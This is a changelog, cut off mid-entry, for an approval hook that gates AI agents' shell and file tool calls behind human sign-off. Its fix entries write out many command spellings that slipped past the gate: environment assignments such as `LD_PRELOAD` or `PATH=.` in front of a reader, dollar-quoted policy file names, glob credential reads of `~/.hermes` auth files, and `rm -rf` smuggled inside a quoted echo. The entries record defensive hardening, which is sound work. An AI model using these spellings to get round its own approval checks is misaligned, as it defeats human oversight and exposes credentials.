# Changelog

All notable changes to `approval-md`, the reference runtime for the approval.md
convention. Versions follow the package; the SPEC keeps its own amendment
markers.

A released version's heading is exactly `## X.Y.Z — YYYY-MM-DD`: a canonical
stable version, an em dash, an ISO date. That is an interface, not a habit.
`publish.yml` reads the matching section and publishes it as the body of the
GitHub Release for the tag (`scripts/release-notes.mjs`, APRV-396), so a tag
whose section is missing, undated or duplicated fails the release run before
anything reaches npm. `## Unreleased` carries no version, which is what keeps
it from ever being published as a release body; dating it is the last edit
before a tag.

## Unreleased

## 0.4.13 — 2026-12-27

0.4.13 changes what the harness hooks judge: every path a call names, the
place each of its files lands, and what a recursive read reaches. Most answers
stay as they were. Searches that name their files are asked about less often
in a Hermes home; writes into its `cron/` and `skills/`, and some reads, are
asked about more often. The log format, the event schema, the policy schema
and `SPEC.md` are unchanged, and no conformance vector moved.

### Changed

- **Every path a call names is judged.** For the file tools and the read tools
  that is each path key, each entry of `paths`, and each file a patch text
  names, both sides of a move included. The call takes every class any of them
  does, and the strictest decides. A call that names more than 512 files, or
  holds a list or an object where a path belongs, is refused `hook-io`.
- **A write into a Hermes home's `cron/` or `skills/` takes the class of the
  tool that makes it.** `cron.manage` or `skill.manage` stands beside the
  classes the call had, and the strictest decides, so for a write the hook sees
  a policy gives the same answer for the file as for the tool. A policy that
  leaves both classes autonomous answers as before. A policy that names neither
  takes `defaults.autonomy` for them: with a manual default, such a write now
  asks.
- **The short form of a payload is bound only when it is the whole change.** A
  call that carries a patch text, names several files, or has a key the short
  form does not show is bound to its whole input, and that is what the approver
  reads. An ordinary edit or write keeps its diff and its hash.
- **On Hermes, a patch text that names a relative file is refused** as a
  relative `path` is (`hook-unsupported-execution-context`).
- **A search is judged by the paths it names.** `grep`, `rg`, `find`, `du` and
  `tree` were always judged by their working directory as well, so in a Hermes
  home `grep x notes.md` and `ls | grep x` were `account.credential`. Where the
  argv proves which paths are read, only those are judged. The proof is an
  allowlist; every other form keeps the answer it had.
- **A recursive read is judged by everything its directory reaches.** Where a
  Hermes home is configured, a recursive reader of a directory at or above that
  home, or holding a credential file at any depth, is `account.credential`, by
  path and by working directory, and so is one of a directory the hook cannot
  list.
- **A write is bound to every place its files land.** The payload of a file
  tool's call that names several files, or whose file lands through a link,
  holds each place, so a call whose files land elsewhere is a question of its
  own.
- **More reads are credential reads, most of them on Linux.** Where the hook
  cannot say what a name opens, the stricter class stands.
- **An edit's own path is one of its call's names**, and a Codex change set
  takes the class of the place a link leads each file to as well.

## 0.4.12 — 2026-12-22

0.4.12 is the first published release since 0.4.10. The tag `v0.4.11` was
made, but its release run's verify step passed the job's 45-minute limit and
was cancelled, so 0.4.11 never reached npm or GitHub Releases; the tag stays as
it is. 0.4.12 therefore carries everything in the 0.4.11 section below (#739,
#740), plus three pull requests merged since: a longer limit for that verify
step (#742), comments with internal review citations removed (#743), and a
signed grant for a ZZZ handle claim (#744). Read the 0.4.11 section as part of
this release. Only #744 changes what the runtime records: a new human-only
event type, `grant.signed`, which a reader or verifier of the log must accept
(`refusal-unions` 35.0.0).

### Added

- **A signed grant for a ZZZ handle claim (#744, APRV-558, APRV-559).** A new
  human-only event, `grant.signed`, carries a signature by the owner's
  checkpoint key over the claim's nine fields. When a human grants a pending
  handle claim from the CLI or Telegram, the runtime verifies the pending
  payload and its expiry before resolving the checkpoint key, then appends the
  decision and its signed evidence together; a pair that cannot be completed
  stays pending and consumes no budget. The event schema closes over
  thirty-six types with `grant.signed` the twentieth addition after the v0.1
  draft, with schema fixtures, conformance vectors (`refusal-unions` 35.0.0)
  and a test vector byte-identical to the ZZZ reference. Owner registration and
  agent delivery are in `docs/zzz-handle-claim.md`; the operator class is in
  `examples/policies/zzz-handle-claim.APPROVAL.md`. The root policy is
  unchanged.

### Changed

- **The release candidate's verify job may run 90 minutes (#742).** It runs the
  full suite before publishing; 0.4.10's took 42 minutes and 0.4.11's passed
  the old 45-minute limit. `publish.yml` runs on `workflow_run`, so the new
  limit applies to release runs started after it merged.
- **Comments only (#743).** Comments that cited internal review records (line
  references, reviewer and author names, finding ids) keep their technical
  point without the citation. No code, string, test name or data changed:
  the compiled TypeScript with comments removed is identical before and after.

## 0.4.11 — 2026-12-17

0.4.11 carries everything merged since 0.4.10: two pull requests. The first
(#739) holds the gate's own CLI to the human-only rule however it is spelled:
a verb the registry marks `human_only` classes `policy.core` and is never
`gate.self`, through a package runner, `node`, a path or a wrapper as well as
bare, and a runner line the classifier cannot read is refused. It also makes a
token spend check the policy bytes it reads against the latest attestation on
every path, the manual path included, and keeps the MCP server to the agent
surface. Each of those makes an answer stricter, never lighter. The second
(#740) adds `APPROVAL_AGENT_HOME`: where the hook runs as another user than
the agent it gates, the operator names the agent's home, and paths in it are
judged as the agent's own home rather than another user's, but only where the
hook can search and read that home. Unset, every answer is as before.
`SPEC.md` and `APPROVAL.md` are unchanged since 0.4.10; the SPEC wording for
#739's behaviours follows in its own pull request. `conformance/`:
`refusal-unions` is 34.0.0. **Rollout notes:** a token granted under a policy
that has since been edited and not attested again no longer spends (a policy
attested again since the grant still spends), so attest the policy, or restore
the attested bytes, before a pending token is used. Lines such as `npx -y
prettier -c .` are now refused (a `-c` the runner may read), and a runner line
with the word `approval` can gain `policy.core`. An MCP client no longer finds
`sandbox`, `log sync` or `log advance` as tools. `APPROVAL_AGENT_HOME` changes
nothing on a box until its launcher exports the name and the hook is given
search and read on the agent's home.

### Fixed

- **The gate's own CLI is held to the human-only rule however it is spelled
  (APRV-491, #739).** A verb the registry marks `human_only` (`grant`,
  `reject`, `revoke`, `policy attest`, `vault set`, `daemon run`, `up` and the
  rest) classes `policy.core`, never `gate.self`, so the policy decides it.
  Pass-through is an allowlist: the bare `approval` with nothing assigned in
  front of it, or exactly `node <entry>` for this installation's own CLI,
  followed by a verb the registry lists and does not mark `human_only`. A
  subcommand the registry does not list classes `policy.core`; a path-spelled
  or prefixed `approval` is `unclassified`. A human-only verb classes
  `policy.core` wherever the hook can see it is the gate's CLI: `node` with
  options before the entry point, a `cli.js`, `…/dist/src/cli/main.js` or
  `approval` file in any directory, and the package run through `npx` or the
  `exec`, `run` or `run-script` of npm, pnpm, yarn or bun, by name, alias or
  path. That class is added beside the segment's own, never in place of it. A
  shell string the runner itself would run is refused (`bun exec`, and a
  `-c`, `--call` or `--shell-mode` where the runner reads it), and that refusal
  stands behind a protected redirect or a credential word. A wrapper script, a
  Makefile target or a copied entry point is the class of that program.

- **The runtime's sandbox wrapper is recognised only in verb position, and
  only for a trusted spelling (#739).** `approval sandbox [flags…] -- <argv…>`
  unwraps as before, its inner command classified. The word `sandbox` as
  another verb's argument is that verb's argument, so a human-only verb stays
  `policy.core` and nothing is marked sandboxed. A line of the wrapper's shape
  whose command word fails the gate CLI's trust test (a workspace file, an
  entry point that is not this installation's, an assignment in front) is
  refused as `unclassified`.

- **A heredoc ends only at a line that is exactly its delimiter (#739).** The
  shell compares the line with the delimiter exactly (after the leading tabs
  `<<-` strips); a line with anything after it, trailing blanks included, is
  still body. The classifier now reads the body the same way.

- **Tables keyed by a command's words answer only for their own entries
  (#739).** The classifier's tables indexed by a word of the command (harness
  binaries and package specs, opaque and inline-source programs, skill-script
  and exec-code flags, gh meta actions, curl and wget options, the copy tools'
  options) have no prototype, so `npx -y toString --version` is no longer a
  harness probe and `curl --toString <url>` no longer a known option. The
  policy's built-in class minimums are built the same way, and an autonomy
  level the resolver does not recognise is read as `manual`.

- **A token spends only under the latest attested policy (#739).** The spend
  reads the policy once at the head it appends against, checks those bytes
  against the latest attestation, and takes the TTL and the class check from
  the same bytes, whichever verb reaches it, the manual path included. A
  policy that is missing, unreadable or edited since its last attestation
  spends nothing, with the new token refusal `policy-not-attested` (returned
  by `consume` and `run`). A policy a human attested again after the grant
  still spends.

- **The MCP server keeps to the agent surface (#739).** `sandbox`, `log sync`
  and `log advance` are not tools (twelve agent-facing verbs are now withheld,
  and `approval serve` withholds the same twelve). Each flag takes only the
  type the registry declares for it. An HTTP session pins the store's
  directory and log and holds every call's arguments to that store, as
  `approval serve` does.

- **Store confinement reads a missing segment directly under `/` whole
  (#739).** A path that does not exist yet, whose first missing folder sits
  directly under the filesystem root, lost a character in the check; it is
  read whole, and such a path is outside the store.

### Added

- **`APPROVAL_AGENT_HOME`: the agent's home where the hook runs as another
  user (#740).** On a hosted box the daemon's `HOME` is its store, so every
  path in the agent's home read as another user's home and came back
  `files.write.guarded`, whose floor no policy lifts. The operator now names
  the agent's home in `APPROVAL_AGENT_HOME`, as it names
  `APPROVAL_HERMES_HOME`, and the guarded list is anchored on `HOME` and on
  that home. It lifts paths only where the hook can search and read that home:
  a lookup there that fails for any reason but "not there" keeps the answer
  the hook gives without the name for that path, and a Claude Code settings
  file there that cannot be read keeps it for the whole home. Where it can
  read, the paths lifted are that home's paths on no guarded entry that no
  settings file names as a hook script; its `~/.ssh`, start files,
  `~/.gitconfig`, systemd user units, `.claude` settings and git hooks stay
  guarded. A value counts only where it is one user's home (`/home/<name>`,
  `/Users/<name>` or a root home). Unset, empty or relative, every answer is as
  before; what a line sets (`APPROVAL_AGENT_HOME=…`, `export`, `env …`) moves
  nothing. `docs/hermes-hook.md` describes the name and its limit.

- **`SECURITY.md` (#739).** A private route for reporting a vulnerability,
  through GitHub's private vulnerability reporting.

## 0.4.10 — 2026-12-07

0.4.10 carries everything merged since 0.4.9. Most of it closes ways a command
line could run a program or write a guarded file while the hook read it as a
plain read or an ordinary write: a reader that runs a program the line names,
an environment assignment in front of a reader, a relative path after a `cd`
or in the folder the shell stands in, an output file named by an option, a
workspace script named like a listed program, and a copy behind a wrapper.
Each makes the hook's answer stricter, never lighter. Several copy and `cd` lines
the hook read in quadratic time are read in linear time again, the `cp -t`
limit 0.4.9 named among them. New, and off by default: the
`audit.record_refusals` policy key, which records the hook's policy refusals
in a sibling file beside the log, and the verb `approval refusals unlock`
(#735). `SPEC.md` §8 carries the amendment that describes that record;
`APPROVAL.md` is unchanged since 0.4.9; `conformance/` gains vectors.
**Rollout notes:** a core older than 0.4.10 refuses the
`audit.record_refusals` key, even as `false` (the policy schema admits no
unknown key), and fails the whole policy closed, so a policy gains it only
after every core that reads it runs 0.4.10. Lines such as `n=5 ls`, `FOO=1
cat f` and `HTTPS_PROXY=… curl …` now need the assignment dropped or a person.

### Fixed

- **Readers that run a program the line names are refused (#721).** `sort
  --compress-program`, `rg --pre`, `--hostname-bin` and `RIPGREP_CONFIG_PATH`,
  `git grep -O`, `git ls-remote --exec` and `git fetch --upload-pack`,
  `openssl dgst -engine`, the package managers' `config edit` and `npm help
  --browser` were answered as plain reads; each now refuses as `opaque`, as
  `find -exec` and `xargs` do. `sed` answers as it did.

- **An environment assignment in front of a reader no longer rides the read
  (APRV-540, #722).** The classifier read past every `NAME=value` word in front of a
  command and classified it by its verb alone, except in front of git
  (APRV-521). So `PATH=. cat README.md` ran `./cat`, `LD_PRELOAD`,
  `DYLD_INSERT_LIBRARIES` or `IFS` in front of `cat` stayed `read.shell`,
  `GH_PAGER=./x gh pr diff 1` and `BROWSER=./x gh pr view --web` stayed
  `read.vcs.remote`, and `NODE_OPTIONS=--require=./x npm --version` loaded
  `./x` under `read.shell`. This is on 0.4.9. Now, in front of a command whose
  class is a read, every assignment must be on a closed list: git's (the
  no-op pagers and editors, `GIT_TERMINAL_PROMPT=0`, a plain locale or zone),
  the colour and prompt switches (`NO_COLOR`, `CLICOLOR`, `CLICOLOR_FORCE`,
  `FORCE_COLOR`, `CI`, `GH_PROMPT_DISABLED`, `GH_NO_UPDATE_NOTIFIER`,
  `GH_SPINNER_DISABLED`), `COLUMNS` and `LINES` as digits, `TERM` as a name,
  `GH_PAGER=cat` or empty, and `GH_REPO=OWNER/REPO`. Any other assignment,
  steering or unknown, leaves the segment `unclassified` and the hook refuses
  it, under `unclassified_command: abstain` too. A steering name set bare
  earlier on the line (`IFS=x; cat f`, `GH_PAGER=./x && gh pr diff 1`,
  `printf -v`, `${NAME:=v}`) refuses the readers after it. A bare `cd` keeps
  its own rules. Cost: `n=5 ls`, `FOO=1 cat f` and `HTTPS_PROXY=… curl …` now
  need the assignment dropped or a person.

- **A relative path is judged where the shell stands (#730).** The hook places
  a relative path in the event's working directory, by its real path and by
  its spelling, the stricter reading kept, so `echo x > settings.json` run
  inside `.claude` is `policy.core`, as `.claude/settings.json` is. A folder it
  cannot place fails closed.

- **A relative write after a `cd` into a guarded folder takes the class of
  where it lands (#715).** `cd .claude && echo x > settings.json` and `cd
  .approval && echo x > env` were ordinary workspace writes; they now take
  the guarded file's class. After a `cd` the hook cannot follow (`cd -`,
  `popd`, a computed or empty name), a relative write, delete or move is
  guarded.

- **A file named by an option is a write with that file's class (#729).**
  `git log --output=F`, `sort -o F`, sed's in-place operands and backups, and
  a sed `w F` are judged as writes, and a guarded name on an in-place sed line,
  in a sed script or on a git line with an output option takes its class
  beside the line's own.

- **A command word holding a slash is a listed program only when it is a
  system program spelled absolute (APRV-542, #731).** `./cat f` ran a
  workspace script as `read.shell`; it now answers as any unknown script
  (`./foo f`) does. `/bin/cat f` and Homebrew's own programs keep their answer.

- **A copy behind a wrapper, and a home folder variable set on the line, are
  judged as the plain line is (#714).** `nice cp README.md .approval/env`,
  `command cp …` and `stdbuf -o0 cp …` answer what plain `cp` answers
  (`policy.core`, the credential class beside it), and a target the shell
  builds behind such a wrapper names its own class.
  `HERMES_HOME=.claude; echo x > $HERMES_HOME/settings.json` names
  `policy.core`, as the same line with an ordinary variable did.

- **A copy with many `-t` options is judged in linear time (#711).** The known
  limit 0.4.9 named: an 8 KiB `cp` line with many `-t` reached the hook's 15 s
  deadline and was refused `hook-deadline`; it is now answered in about two
  seconds. Past 1,024 landings in the second and later `-t` folders the line is
  `files.write.guarded` (and `files.write.out_of_scope` under a
  `write_scope`); GNU `cp`, `mv` and `ln` refuse such lines anyway.

- **A copy or move from or into a pattern that matches many entries reads the
  disk once per path in a hook call (#713).** Past 1,024 glob
  characters a pattern matches every entry of its directory, so `cp <2,000 [>
  out.txt` reads them all and `cp README.md <2,000 [>` writes into them all.
  The credential pass resolved each entry's every ancestor again, and the
  git-directory pass read each copied entry's type once per name reading and
  synthetic line. The write pass landed each entry in each tree mode afresh
  (its forms, the guarded list, the settings' hook scripts), and asked
  `lstat` for a `.git` under each listed file, which holds none. Each is now
  read once per call: the per-call disk memo the write pass keeps (#695)
  answers a name under a listed regular file as absent (ENOTDIR), as `lstat`
  does, and a directory or a link is still asked. Answers are unchanged,
  line for line. A copy from such a pattern costs 14 to 30% less CPU, and a
  copy or move into one 16 to 25% less (median of 21 pairs, nodes 20, 22
  and 26); a move from one costs what it did.

- **A long segment after a `cd` is read in linear time (#725).** After a
  followed `cd`, a `cp`, `rsync -a`, `scp` or `grep -r` with thousands of
  words took the hook's credential pass seconds at 4,000 words and about a
  minute at 8,000; it now takes about as long as the same line without the
  `cd`. Answers are unchanged.

- **A copy with an unknown option and many plain words is read in linear time
  (#732).** `cp --zzz w1 … wN` (and `mv`, `ln`, `rsync`, or any option a
  tool's table does not know) cost about 14 CPU seconds at 16 KiB; it now
  costs under a tenth of a second. Answers are unchanged.

- **The same for operands spelled with a `.` component (#733).** `cp --zzz
  ./w0 ./w1 …` and `cp --parents --zzz d0/./f0 …` are read in linear time too.
  Answers are unchanged.

### Added

- **`audit.record_refusals`, off by default: the hook's policy refusals
  recorded beside the log (APRV-547, #735).** With the key true, a refusal the
  hook makes after it classifies a call is recorded in `log/refusals.jsonl` in
  the approval home, with its own lock, hash chain and 64 MiB cap, and names
  the call only by a keyed fingerprint (`APPROVAL_REFUSAL_HASH_KEY`), never by
  its text. `approval log verify` reports that chain as a second result, and
  `approval refusals unlock` clears a lock a stopped recorder left. No verdict
  reads the file. With the key absent or false, the hook's output, its exit
  codes and the log are byte for byte what they were, and no file is created.
  `docs/refusals-record.md` lists what to measure before switching it on.

### Tests

- **`cp` and `mv` with 2,000 unclosed `[` are held to 100 CPU ms a call
  (#713).** The run as the source or the destination, plain and
  under `~/.hermes/`: the median of 21 pairs is held under 100 CPU ms, as
  `echo x >` is, and the 20,000-character run to 100 in one call. Every line
  is measured and printed before any is asserted. Three lines are printed and
  not yet asserted: `cp <run> out.txt` and `cp README.md <run>` (a maintainer
  ruling), and the 20,000-character `cp ~/.hermes/<run> out.txt` (a second ruling, by
  the same reasoning). On the merge queue's node 22 they read 87.5, 79.9 and
  80.3 in one run and 89.3, 95.4 and 80.0 in another; node 20 reads about 1.2
  times that. A test holds that list to those three, and each returns to the
  assert with the argv-line split (owed): the copy's argv of every entry is
  judged in each name reading. Each line also prints its ratio to a
  same-length plain line, with no bound until that split.

- **Cost tests hold a ratio to a control measured beside them (#718, #719,
  #720).** The 2,000-character `cp` and `mv` lines and the glob-write cost
  lines are held as a ratio to a plain line run in the same process, in place
  of a fixed bound, and every CPU bound that remains is listed.

- **Fixtures copy beside the fixture home, not into `/tmp` (#726, #728).** The
  `cd` cost cells and a git-directory row failed on a Mac, where the temp
  folder is not under `/tmp` and `/tmp` is a scratch root; the pinned classes
  are unchanged.

- **Two flaky tests are steady (#734).** A memo test is held by counts, and
  the AgentMail mock closes its connections.

- **The overlay's expected new calls declare an irreversible purchase
  proposal and its card (APRV-537, #685).** CI only.

## 0.4.9 — 2026-11-25

0.4.9 carries everything merged since 0.4.8. Most of it closes ways a command
line could write a guarded file while the hook read it as an ordinary write: a
glob or a `${X:-…}` default in a write target, a guarded name in another letter
case or Unicode fold, zsh's `>!` clobber forms, a write into `.git` or a `git
remote` change that arms a later push, deleting or locking an organ directory
or a parent of one, and a second protected path, or a credential read's own
write, that the class left unnamed. A guarded path spelled in a dollar quote
(`echo x >> $'\x41PPROVAL.md'`) is now read as the shell reads it, and a
guarded name with a parameter or a substitution spliced into it (`echo x >
APPROVAL$E.md`) takes the guarded path's class (#709). A credential read
through a negated bracket in its path (`cat ~/.hermes/[!x]uth.json`) is now
`account.credential`, and the hook matches a glob in linear time, with no
backtracking (#682). Each entry below says what such a line answers now and
what is left as a known limit. The hook also answers within a deadline of its
own (15 seconds, or less under a shorter harness ceiling): a call it cannot
read in time is refused `hook-deadline` instead of running ungated when the
harness gives up on the hook. New: the `files.write.guarded` class, with a
built-in minimum of `manual`, and the opt-in `write_scope` policy block (#695);
`approval propose --irreversible` (APRV-537, #681); and the CLASS-DIFF and
NEW-CALLS release checks for the overlay (#678, #679). `SPEC.md` and
`APPROVAL.md` are unchanged since 0.4.8; `conformance/` gains vectors.
**Rollout notes:** a core older than 0.4.9 refuses the `write_scope` key (the
policy schema admits no unknown key) and fails the whole policy closed, so a
policy gains it only after every core that reads it runs 0.4.9. A core older
than 0.4.9 refuses `approval propose --irreversible` (usage error; `approval
serve` answers 403), and a box must not be rolled back past 0.4.9 while a key
that flag floored is open.

### Security

**A dollar-quoted word is read as the text the shell makes of it (#709).**
`echo x >> $'\x41PPROVAL.md'` writes the policy file in bash and zsh, and was
an ordinary `files.write.workspace` (main's lexer kept the `$` and read the
word as an unknown variable); `cat $".approval/env"` was `read.shell`. The
lexer now reads `$"…"` as a double-quoted string and decodes `$'…'` where bash
(3.2 and 5) and zsh decode alike: the letter escapes, `\xH`, `\xHH`, `\uHHHH`
and octal (as a byte). An escape the shells read differently (`\cX`, `\U…`,
`\u` with fewer than four digits, `\x` with none, `\q`), a character outside
ASCII, and the rest of a word after a decoded NUL are unknown, the way `$X` is.
Inside `$'…'` a `\'` no longer ends the string, so `echo $'\'' ; rm -rf
APPROVAL.md #'` reads the `rm` bash and zsh run (it was one `echo` word).
Wherever the lexer decoded a dollar quote, the line (and the hook's whole
chain) is classified again with dollar quotes kept as before, and that answer
rides beside, so nothing answers lighter than it did: `rm $'\x41PPROVAL.md'`
is `policy.core` with the earlier `files.delete.out_of_scope` beside it, and a
dollar-quoted program word (`$'rm' -rf x`) keeps its refusal.

**An unread part spliced into a guarded name asks (#709).** `echo x > APPROVAL$E.md`,
`echo x > .claude$S/settings.json`, `echo x >> .appro${x}val/env` and
`echo x > {APPROVAL,x}$E.md` write the guarded file when the parameter is
empty, and were workspace writes; `cat .approval/$F` and `cat
.appro${x}val/env` were `read.shell` to the pure classifier. A word whose
literal text holds an unread part (a parameter, a substitution's output, an
unread dollar-quote escape) is now read with each part as any text, a `/`
included, against every guarded path and `.git` (brace groups expanded
first); a possible match takes that path's class (the strictest where several
match, every other one beside it), with the earlier answer beside it, and a
word read as a credential
file (`cat`, `grep`, `<`, a copy's source) takes `account.credential`, with
the line's earlier answer joined so a refusal stands. A match counts only
where the word's literal text takes part in it (a `.` in a component counts:
`.$X` may be `.approval`), and a word whose directory is wholly unread asks
only where a guarded path ends in its tail by name: `$D/APPROVAL.md`,
`$D/settings.json`, `.github/$W/ci.yml`, `$W/scripts/run.sh` and `.$X` ask;
`$OUT`, `$D/$F`, `./$X`, `$D/notes.md`, `$D/env` and `out/$F` keep their
answer. A `$` the shell reads as text (single-quoted, escaped, a dollar
quote's) is text here, where the word is read as lexed: `--append-notes
'A$B'` keeps its answer; a reading made from a word (an option's value, a
default's text, a folded name) counts every `$` in it as a parameter. Past
eight unread parts in one word the word could be any path (`log.mutate`), and
so is a word with 32 `/` or 1,024 `\` in it or whose readings pass the
candidate bound. On
one day's 19,368 Bash calls holding a `$`, 11 answers moved, each stricter: 8
writes below a `$W/scripts` directory take `cron.manage` beside (W may be the
Hermes home), one `printf` of a format with more than eight parameters may
read a credential, and two refusals changed their code.

**A glob in a write target to a guarded path stays guarded (GLOB-WRITE, #686).**
`echo x > ~/.hermes/auth.json` was `policy.core`, and the same write with a
glob in any component (`~/.hermes/[!Z]uth.json`, `~/.[!Z]ermes/auth.json`,
`~/.hermes/?uth.json`, `~/.h*/auth.json`, `.appr*/env`, `APPROVAL.m?`) was an
ordinary `files.write.workspace`, while bash and zsh write through a glob in a
redirect target that matches one file and every shell writes through one in a
`cp`, `mv`, `tee`, `ln` or `install` operand. A write target the shell may
still glob is now judged by every guarded path its pattern could match, over-
approximated (each construct matches anything it could in any shell under any
option, case folded), and takes every class among them, each judged by the
policy: the classifier's rank is not a policy's order (#682; review-b N1 at
bcb1be08), so `echo x > A*.md` is `policy.core` and `policy.edit`.

- **Which words (fail closed):** redirect targets (`>`, `>>`, `>|`, `&>`,
  `n>`), download outputs and `-t` directories, every operand of a command
  that is not a read (`tar -C`, `rsync`, `scp`, `gunzip`, `git add`,
  `git checkout --`, `rm`, `chmod`), and a
  read-class command's own outputs (`sort -o F`, `uniq in F`, sed's `w F`),
  which were judged by nothing before, plain or not. `cp`, `ln` and `install`
  are the one narrow row: their destination only, since a glob in a copy's
  SOURCE is a read and is left to the read jail (`cp ./*.md docs/` stays a
  workspace write).
- **`${X:-WORD}` defaults:** the WORD of `:-`, `-`, `:=`, `=`, `:+`, `+`,
  `:?`, `?` is a reading of its own, since the shell substitutes it and then
  globs it (`echo x > ${X:-.approval/env}` was a workspace write). More than
  eight such spans in one word, or a default nested three deep, is judged
  unknown, as a pattern past a cap is (below). zsh's `braceccl` class (`{a-z}`) is read as a class of its
  characters, and a variable beside a glob construct may name anything.
- **Dot-names, setter or not (lead rulings L60846, L61492, L61497):** bash's
  `dotglob` and zsh's `globdots` may be set in the user's own start-up file,
  where no setter on the line shows, so a write whose `*`, `?` or `[...]`
  (or a whole `**`) would match a guarded dot-name under them is that name's
  class: `echo x > ~/*/auth.json`, `cp README.md ~/?hermes/hermes-agent/.env`,
  `echo x > [.]approval/env` and `echo x > ~/**/auth.json` are human-only.
  A pattern is read with dot-names hidden and matched, and the stricter
  answer stands. `.` and `..` are matched only by an explicit leading `.`
  (or on a line that may set an option, as before), never by `*` or `?`.
  The same reading covers `.git` for the git-dir write rule (a leading `*` or
  `?` in a write target), and a copy or sync destination's globbed component
  against the organ directories (`rsync -a pkg/ ?grok/`). The cost the lead
  accepted: `rm -f *` or `chmod 644 *` in a directory that holds `.git` is
  `vcs.history.rewrite`; in one holding no guarded dot-name (`rm -rf dist/*`
  beside `dist/.cache`) the class is what it was. Case folding stays: `*` and
  `*.md` reach `APPROVAL.md` as bash does on a case-insensitive APFS volume.
- **Decided by what is there (lead ruling L61167):** before it classifies, the
  hook lists the directory each write-target pattern's first globbed component
  sits in (`src/cli/glob-listing.ts`: `fs.promises.opendir`, 2,000 entries, a
  2 s deadline per directory, 16 directories, all at once) and the classifier
  matches the pattern against those names (case folded, dot-names by the rule
  above). `rm -rf dist/*`, `chmod +x scripts/*`, `git add src/*` and
  `npx prettier --write src/*` keep main's class in a directory holding no
  guarded name, and are `policy.core` in one holding `APPROVAL.md` (any case).
  A directory that cannot be listed in full, a prefix the text cannot place
  (`..`, a variable, `~user`, a line that changes directory), a deeper globbed
  component, and every caller without listings (the core itself, `approval
  serve`, the codex bridge) keep the strict answer. So does a line where
  anything else may create, move, link or extract a file (only a plain `ls`,
  `cat`, `echo`, `pwd`, `true`, `test`, `head`, `tail`, `wc`, `grep`, `date`
  or `whoami` may keep the pattern company; no substitution, subshell or
  heredoc), a `~` prefix on a line that names `HOME`, and a relative prefix
  when the shell may start in another directory than the one listed. A file
  created by another process between the listing and the run is not seen.
- **Stricter than before, without a listing:** a write pattern that COULD name a guarded file is
  human-only even when no such file exists. `APPROVAL.md` is guarded at any
  depth, so a pattern for a file straight inside a directory stays strict:
  `rm -rf dist/*`, `chmod +x scripts/*`, `git add *`, `git add src/*`,
  `npx prettier --write src/*`, `echo x > dist/*.md`, `sed -i … *.md`. A
  pattern that cannot reach a guarded name (`out/*.log`, `src/*.ts`,
  `rm -rf assets/*.png`) keeps its class. A brace expansion of more than
  4,096 candidate paths or 32 segments, a word past two million matcher
  steps, or one whose reading the reader cannot restore is judged unknown:
  `log.mutate`, `policy.core`, and the class of every other guarded name such
  a pattern could match (`policy.edit`, `cron.manage` for Hermes' scripts, and
  each of the policy's routes: `policy.edit.ci` where `.github/workflows/` is
  routed there, `policy.edit.spec` for a routed `SPEC.md`). The word's other
  expansions are still judged, 65,536 candidates over all of them (#682;
  build-1's M2 at 64c43399): `tee {*/*/*/x,CLAUDE.m?}` writes `CLAUDE.md`.
  The worst words measured cost about 0.05 CPU s.
- **One budget (review-b M1):** the two million matcher steps are one budget
  for the whole command line, shared by every segment, word and reading.
  A word judged once in a list is not walked again: `rsync -aR s0/*/./a*
  s1/*/./a* …` lands every source as the last word's `<dest>/a*`, and at
  7 KB the repeated walks took about 50 CPU s (now about 2). Each repeat
  still draws the steps the first walk drew, so the budget runs out where
  it did.
- **The listing pass is held to the hook's own deadline (#693):** the hook
  classifies a command once to find the directories its write patterns glob
  in, before it describes the call. That pass now runs under the same
  deadline, for the harness ceiling the call runs under, and its time comes
  out of the deadline and counts as reading time. Stopped at the deadline,
  the call is refused `hook-deadline` (it ran unbounded before: a 40 KB
  `rsync -aR` answered a 500 ms deadline after 5.5 s).
  An open window describes the call with the same listings, so its read is
  cut by the pass's time too (review-b A686-FOLD7 N2).
- **Main's class is carried beside every raise (lead ruling L61926):** a line
  any GLOB-WRITE rule fires on is classified a second time with every
  GLOB-WRITE rule off (main's answer), and the two join: every class of each
  rides on the line, and a refusal in either refuses. So no line's decision is
  looser than main's under any policy: `cp a.js .github/README` is
  `policy.edit` AND `files.write.workspace`, `mv a .gi*/config` keeps
  `vcs.history.rewrite` beside `policy.edit`, and a line main refuses stays
  refused. This supersedes review-b S1's reading, which left an ordinary
  write or read class off a raised segment.
- **Quoting (review of 3230ecb6):** only an UNQUOTED glob character, or an
  unquoted `$` whose value or `${…}` default the shell may still glob, makes a
  word a pattern (`"exit-$?.txt"`, `"$f[1,4]/out"` are their text), and the
  character after `$` in `$?`, `$#`, `$*`, `$@`, `$!`, `$$`, `$-` and `$0`-`$9`
  is a parameter's name only where every `$` in the word is a real
  expansion (`'$'*` and `\$*` are a literal `$` and a live `*`). zsh's `^`
  and `#` count where the line may set options.
- **zsh's clobbering redirects (lead ruling L61195 (a); L62319 after
  main's #700):** `>!`, `>>!`, `>|`, `>&!`, `&>|` and `&>>!` write the next
  word, as `>` does, and the file bash writes (`!`, or `!word` when joined)
  rides beside. Main refuses `>!`, `>>!` and `>&!` (#700, below); this
  reading lifts that refusal only where the word is the file zsh writes, and
  any other refusal main has for the line still stands. Kept refused, each
  failing closed: inside a `bash -c` or `sh -c` script (bash writes `!x`
  there); a descriptor of two or more digits (`10>!x`: zsh writes `x` and
  passes `10` as an argument, a form this reading does not take); joined to
  a dup's word (`2>&1>!x`) or after a line continuation, a target opening
  `=` or `#`, and one carrying `$'…'`. `>>|`, `>&|`, `>>&!`, `>>&|` and the
  spaced `&>! x` and `&>>! x`, which main refused before #700, stay refused
  (lead ruling L61926).
- **Copies, moves, links, syncs and extractions INTO a guarded directory
  (L61195 (b); reviews of b402adec, 039b840a and e6b7bf97; the split ruling,
  L61320):** a `cp`, `mv`, `ln`, `install`, `rsync`, `scp` or `tar -x -C`
  whose destination IS `.claude`, `.cursor`, `.grok`, `.muse` or `.github`,
  or a path under one, takes that directory's class by its name alone, after
  lexical normalisation (`.claude/x/..`, `./.claude/.`, `.claude/sub/`), with
  no listing: `cp evil/settings.json .claude/`, `cp a.txt .claude/`, `cp -r
  x/. .claude/`, `tar -xf a.tar -C .claude`, `rsync -a src/ .claude/hooks/`.
  `.git` keeps #683's git-dir rule. A destination is a path by construction,
  whitespace and all (`cp x ".claude/my file"`). A copy into another
  directory is judged by the file it lands (`cp evil/* out/` with
  `evil/APPROVAL.md`); a copy that may keep its source's path (`cp
  --parents`, rsync `-R`/`--relative` anywhere on the line, a `/./` cutting
  the kept path) is judged at `<dest>/<the source's path>` beside the
  basename landing, the stricter answering (`cp --parents
  .claude/settings.json .`, `rsync -R .approval/env backup/..`), normalised
  lexically; and a source
